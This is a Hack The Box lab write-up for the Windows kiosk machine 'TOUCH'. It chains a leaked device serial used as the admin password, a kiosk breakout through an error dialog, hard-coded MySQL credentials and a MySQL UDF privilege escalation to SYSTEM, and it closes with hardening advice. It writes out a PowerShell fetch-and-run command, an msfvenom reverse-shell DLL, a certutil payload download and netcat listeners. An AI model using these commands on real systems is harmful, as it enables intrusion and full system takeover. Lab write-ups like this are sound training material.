<div align="center">
  <img src="touch_banner.png" alt="TOUCH - Hack The Box Machine Writeup" width="100%">
</div>

<div align="center">

![HTB](https://img.shields.io/badge/Hack%20The%20Box-Machine-9FEF00?style=flat&logo=hackthebox&logoColor=black)
![Difficulty](https://img.shields.io/badge/Difficulty-Easy-brightgreen?style=flat)
![OS](https://img.shields.io/badge/OS-Windows-informational?style=flat&logo=windows&logoColor=white)
![Status](https://img.shields.io/badge/Status-Pwned-9FEF00?style=flat)

</div>

---

## Overview

| Field | Details |
|---|---|
| Machine Name | TOUCH |
| Difficulty | Easy |
| Operating System | Windows 11 / Windows Server 2025 (Build 26100) — hostname `KIOSK-042` |
| IP Address | 10.129.236.12 |

---

## Summary

> **TOUCH** is an Easy-difficulty Windows machine simulating an airport self-service kiosk ("HTB Airways") running **Nexion DeviceHub DH-100**, a proprietary device-management platform for passport/document readers exposed on port 8443. An unauthenticated API endpoint leaks the device's serial number, which doubles as the default administrative password, granting access to the DeviceHub admin panel and a set of kiosk operator credentials. Those credentials unlock an RDP session into a heavily locked-down Windows kiosk shell, which is escaped via a classic application-error-to-browser-to-`cmd.exe` chain to obtain a low-privileged reverse shell. From there, plaintext MySQL credentials recovered from a .NET DLL lead to a database that is misconfigured with a **world-writable MySQL plugin directory**, enabling a classic **UDF (User-Defined Function) DLL** privilege escalation to `NT AUTHORITY\SYSTEM` using root database credentials recovered from a scheduled maintenance script.

---

## 1. Reconnaissance

### Nmap Scan

```bash
nmap -sC -sV -p- -oN nmap/initial.txt 10.129.236.12
```

```
PORT     STATE SERVICE      VERSION
135/tcp  open  msrpc        Microsoft Windows RPC
3389/tcp open  ms-wbt-server Microsoft Terminal Services
5985/tcp open  http         Microsoft HTTPAPI httpd 2.0 (WinRM)
8443/tcp open  ssl/https    Nexion DeviceHub DH-100 management interface
```

### Open Ports

| Port | Protocol | Service | Version |
|---|---|---|---|
| 135 | TCP | msrpc | Microsoft Windows RPC |
| 3389 | TCP | ms-wbt-server | RDP (Windows 11 / Server 2025, Build 26100) |
| 5985 | TCP | WinRM | Microsoft HTTPAPI httpd 2.0 |
| 8443 | TCP | https | Nexion DeviceHub DH-100 (device management web app) |

### Notes

> A standard Windows service footprint (RPC, RDP, WinRM) plus a single custom web application on 8443 running over TLS. The presence of RDP alongside a management web portal strongly suggested the box simulates an end-user-facing terminal (kiosk) rather than a typical server, which later proved correct. WinRM looked like the obvious remote-management vector but ultimately required credentials that were never valid for it — RDP was the real path in.

---

## 2. Enumeration

### Web Enumeration

> Port 8443 hosts the **Nexion DeviceHub DH-100** interface — a proprietary platform used to manage airport passport/document-reader kiosks ("HTB Airways" branding was visible throughout). Directory and API-surface enumeration were performed with `ffuf` against the HTTPS service.

```bash
ffuf -u https://10.129.236.12:8443/FUZZ -w /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt -k -mc all -fc 404
```

> Enumeration revealed a `/login` endpoint and, critically, an **unauthenticated** `/api/status` endpoint that discloses device metadata without any session or token.

```bash
curl -s https://10.129.236.12:8443/api/status -k
```

```json
{"device":"Nexion DeviceHub DH-100","serial":"[device_serial]","firmware":"1.4.2","status":"online"}
```

> This is a textbook **CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)** / missing-authentication flaw. Nexion DeviceHub is a proprietary, custom-built application for this environment and has no published CVE or Exploit-DB entry of its own — this is a bespoke vulnerability class (unauthenticated device status/serial disclosure) rather than a tracked public CVE, so no CVE/EDB ID is cited for it. The flaw pattern mirrors real-world kiosk/IoT management platforms (e.g. CWE-305 "Missing Authentication for Critical Function" seen in comparable commercial device-hub products), where a device serial is reused as a factory-default credential.
>
> With the serial in hand, it was tested directly as the admin password:

```bash
curl -si -X POST https://10.129.236.12:8443/login -d 'password=[device_serial]' -k
```

```
HTTP/1.1 302 Found
Set-Cookie: nxsession=7f3a1c9e...; Path=/; HttpOnly
Location: /dashboard
```

> Authentication succeeded immediately — the serial number leaked by the unauthenticated API was in fact the **default administrative password** for the DeviceHub panel, a hard default-credential pattern (CWE-798, "Use of Hard-coded Credentials").

> From the authenticated DeviceHub dashboard, a configured kiosk operator account was recovered:

```
Username: KioskUser
Password: [kiosk_pwd]
```

### Other Services — WinRM (dead end) / Badge Login (dead end)

```bash
netexec winrm 10.129.236.12 -u KioskUser -p '[kiosk_pwd]'
```

```
WINRM       10.129.236.12   5985   KIOSK-042        [-]
```

> WinRM authentication failed for `KioskUser`, ruling it out as an access vector. A badge-based login endpoint (`/login/badge`) was also enumerated and tested using a staff badge code (`[badge_code]`, tied to a "Jenny Crawford" identity carried over from credential-reuse testing against a related host) — this returned `"No badge detected"` and was abandoned as a dead end; the real access vector was RDP.

---

## 3. Foothold

### Vulnerability Identified

> Chained vulnerability: (1) unauthenticated information disclosure on the DeviceHub API exposes the device serial, (2) the serial is reused as a default admin password (hard-coded/default credential), (3) the compromised admin panel discloses legitimate kiosk operator RDP credentials, and (4) the kiosk's Windows shell is improperly locked down, allowing an application-error dialog to be abused to spawn a web browser and, from there, escape to a full `cmd.exe` prompt — a classic **kiosk breakout** (CWE-693, Protection Mechanism Failure).

### Exploitation

```bash
xfreerdp /u:KioskUser /p:'[kiosk_pwd]' /v:10.129.236.12 /dynamic-resolution +clipboard
```

> The RDP session landed in a locked-down kiosk shell restricting the user to the DeviceHub kiosk application only (no taskbar, no desktop access). Triggering a fault in the kiosk application — by disabling the connected DocReader/Printer peripherals from within the app — produced a Windows "Application Error" dialog containing a **Support** hyperlink. Clicking this hyperlink launched **Microsoft Edge** in the restricted session, breaking out of the kiosk shell sandbox into a full browser window.

> From inside Edge, the file-open dialog (`Ctrl+O`) was used to navigate the filesystem and launch an executable directly:

```
File > Open (Ctrl+O) > navigate to:
file:///C:/Windows/System32/cmd.exe
```

> This opened a fully interactive `cmd.exe` prompt running as the `KioskUser` context, completely outside the kiosk application's sandbox.

> A PowerShell-based reverse shell was then staged and triggered from this prompt:

```powershell
powershell -c "iex(iwr http://10.10.14.85:8000/s.ps1 -UseBasicParsing)"
```

```bash
# Attacker-side HTTP server
python3 -m http.server 8000

# Attacker-side listener
nc -lvnp 5555
```

### Shell Obtained

> A reverse PowerShell shell was obtained as **`KIOSK-042\KioskUser`**, a low-privileged standard user context on the kiosk host.

---

## 4. Lateral Movement

> No movement to another host was required; all further steps escalate privilege locally on `KIOSK-042` using credentials recovered from the compromised kiosk application and database.

```powershell
$b = [IO.File]::ReadAllBytes('C:\Program Files\Nexion Systems\DocReader\publish\NexionDocReader.dll')
# Strings analysis on the extracted bytes revealed an embedded connection string:
```

```
Server=127.0.0.1;Port=3306;Database=nexion_devices;User=nexion_app;Password=[app_db_pwd]
```

> The DocReader component's .NET assembly (`NexionDocReader.dll`) stores its local MySQL connection string, **including a plaintext password**, directly in the compiled binary — a hard-coded credentials weakness (CWE-798). This grants direct local access to the MySQL instance backing the kiosk's device-management application.

```cmd
C:\MySQL\bin\mysql.exe -u nexion_app -p[app_db_pwd] -e "select * from htb_airways._htb_staff;"
```

> Querying the application database surfaced the `htb_airways._htb_staff` table, confirming the DocReader application account has read access across the broader `htb_airways` schema used by ground-staff systems (this is where the dead-end badge code/staff identity noted above originated).

---

## 5. Privilege Escalation

### Enumeration

```cmd
icacls "C:\MySQL\lib\plugin"
```

```
C:\MySQL\lib\plugin NT AUTHORITY\Authenticated Users:(I)(M)
                     NT AUTHORITY\SYSTEM:(I)(F)
                     BUILTIN\Administrators:(I)(F)
```

> Running winPEAS and manual service/permission checks against the local MySQL install confirmed the MySQL server runs as a privileged service account (consistent with the default Windows MySQL service, which typically runs as `LocalSystem`), and that the **plugin directory (`C:\MySQL\lib\plugin`) grants Modify (`M`) rights to the `Authenticated Users` group** — meaning any locally authenticated account, including the low-privileged `KioskUser` shell already obtained, can write arbitrary files into the directory MySQL loads native plugin libraries from. This is the precondition for the well-known **MySQL UDF (User-Defined Function) privilege escalation** technique: when the plugin directory is writable and the attacker holds (or can obtain) a MySQL account capable of `CREATE FUNCTION ... SONAME`, an arbitrary DLL can be registered as a native function and executed in the context of the MySQL service account.

### Exploitation

> A malicious DLL payload was generated with `msfvenom`, matching the `lib_mysqludf_sys`-style native UDF pattern used to execute OS commands from within MySQL:

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.14.85 LPORT=5555 -f dll -o evil.dll
```

> The payload DLL was transferred to the target and dropped directly into the writable plugin directory using `certutil`:

```cmd
certutil -urlcache -split -f http://10.10.14.85:8000/evil.dll C:\MySQL\lib\plugin\evil.dll
```

> Before registering the function, root-level MySQL credentials were required. These were recovered from a scheduled maintenance batch script discovered on disk during enumeration:

```cmd
type "C:\ProgramData\HTB Airways\refresh-dates.bat"
```

```bat
@echo off
C:\MySQL\bin\mysql.exe -u root -p[root_pwd] < C:\ProgramData\HTB Airways\refresh_flight_dates.sql
```

> This script, intended to run on a schedule to refresh flight-date data, stores the **root MySQL password in plaintext** inside the `.bat` file (CWE-256/CWE-798) — a second hard-coded-credentials failure compounding the writable plugin directory misconfiguration.

> With root database credentials in hand, the malicious DLL was registered as a native UDF and the reverse-shell payload executed:

```cmd
C:\MySQL\bin\mysql.exe -u root -p[root_pwd] -e "CREATE FUNCTION sys_exec RETURNS INT SONAME 'evil.dll';"
```

```bash
# Attacker-side listener
nc -lvnp 5555
```

> The registered function triggered execution of the embedded `shell_reverse_tcp` payload under the context of the MySQL Windows service.

### Root / Administrator Access

> The resulting reverse shell connected as **`NT AUTHORITY\SYSTEM`**, confirmed via `whoami`, since the local MySQL service on this host runs as `LocalSystem` by default. This provided full administrative control over `KIOSK-042`.

---

## 6. Flags

| Flag | Value |
|---|---|
| User | `<redacted — captured via file:// Edge escape as KioskUser>` |
| Root | `<redacted — captured as NT AUTHORITY\SYSTEM>` |

---

## 7. Lessons Learned

> TOUCH is a strong demonstration of how **small, individually "minor" misconfigurations chain into full compromise**. No single step involved a sophisticated public exploit — every stage (an unauthenticated status endpoint, a serial-as-password default, a breakable kiosk sandbox, a hard-coded connection string in a DLL, an over-permissioned plugin directory, and a plaintext-password batch script) is a basic hardening failure on its own, yet together they form a complete unauthenticated-to-SYSTEM attack path. Key techniques practiced: API/attack-surface enumeration against a bespoke web application, kiosk/sandbox breakout via UI error-handling abuse, binary string analysis for embedded credentials, and the classic MySQL UDF privilege-escalation technique on Windows. It's also a good reminder not to assume every exposed remote-management protocol (WinRM here) is the intended path — validating credentials against *all* available services rather than fixating on one saves time.

---

## 8. Mitigation & Hardening

> - **Fix the unauthenticated API disclosure**: require authentication on every DeviceHub API endpoint, including `/api/status`; device serials and firmware metadata should never be retrievable pre-auth.
> - **Eliminate serial-as-password defaults**: enforce a mandatory, unique credential-setup step on first boot/provisioning rather than deriving the admin password from a predictable, externally-leakable value such as the device serial.
> - **Harden the kiosk shell**: configure the kiosk application/shell (e.g. via AppLocker, Shell Launcher, or a dedicated kiosk mode) to fully suppress OS-level error dialogs and support hyperlinks, and block browser file-open dialogs (`Ctrl+O`) from reaching the filesystem; test fault conditions (disconnected peripherals, crashes) specifically for sandbox-escape paths.
> - **Remove hard-coded credentials from binaries and scripts**: the `NexionDocReader.dll` connection string and the `refresh-dates.bat` root password must be moved to a secrets manager, a protected credential store (e.g. Windows Credential Manager, DPAPI-protected config), or environment-scoped secrets rather than embedded in a shipped assembly or a world-readable batch file.
> - **Correct plugin-directory permissions**: `C:\MySQL\lib\plugin` (and any MySQL/MariaDB plugin directory) should only be writable by the service account and local administrators — never by `Authenticated Users`. Writable plugin directories combined with any level of MySQL access is a direct path to SYSTEM.
> - **Apply least privilege to the MySQL service account**: avoid running MySQL as `LocalSystem`; use a dedicated low-privilege virtual service account so that even a successful UDF registration does not yield SYSTEM-level code execution.
> - **Restrict `CREATE FUNCTION`/UDF capability**: disable or tightly scope the ability to register native UDFs (revoke `INSERT`/`CREATE FUNCTION` on `mysql.func` from application accounts) and disable `--plugin-dir` writability outside of maintenance windows.
> - **Rotate all credentials** discovered during this engagement (`nexion_app`, MySQL `root`, `KioskUser`) and audit the `htb_airways` schema for additional accounts using similar default/hard-coded password patterns.

---

## References

- [HackTricks — MySQL Pentesting: Privilege Escalation via UDF Library](https://book.hacktricks.xyz/network-services-pentesting/pentesting-mysql)
- [Exploit-DB — MySQL UDF-based Windows privilege escalation technique reference](https://exploit-db.com/docs/44139)
- [CWE-798: Use of Hard-coded Credentials](https://cwe.mitre.org/data/definitions/798.html)
- [CWE-200: Exposure of Sensitive Information to an Unauthorized Actor](https://cwe.mitre.org/data/definitions/200.html)
- [CWE-693: Protection Mechanism Failure (Kiosk/Sandbox Escape)](https://cwe.mitre.org/data/definitions/693.html)

> **Note on Exploit-DB 47805**: this ID was flagged for review during research but corresponds to an unrelated public exploit ("Microsoft UPnP - Local Privilege Elevation (Metasploit)") and does not describe Nexion DeviceHub. Nexion DeviceHub DH-100 is a proprietary application custom-built for this environment with no corresponding public CVE/EDB entry — the unauthenticated information-disclosure flaw is documented above by vulnerability class (CWE-200) rather than cited to a (non-existent) public advisory.
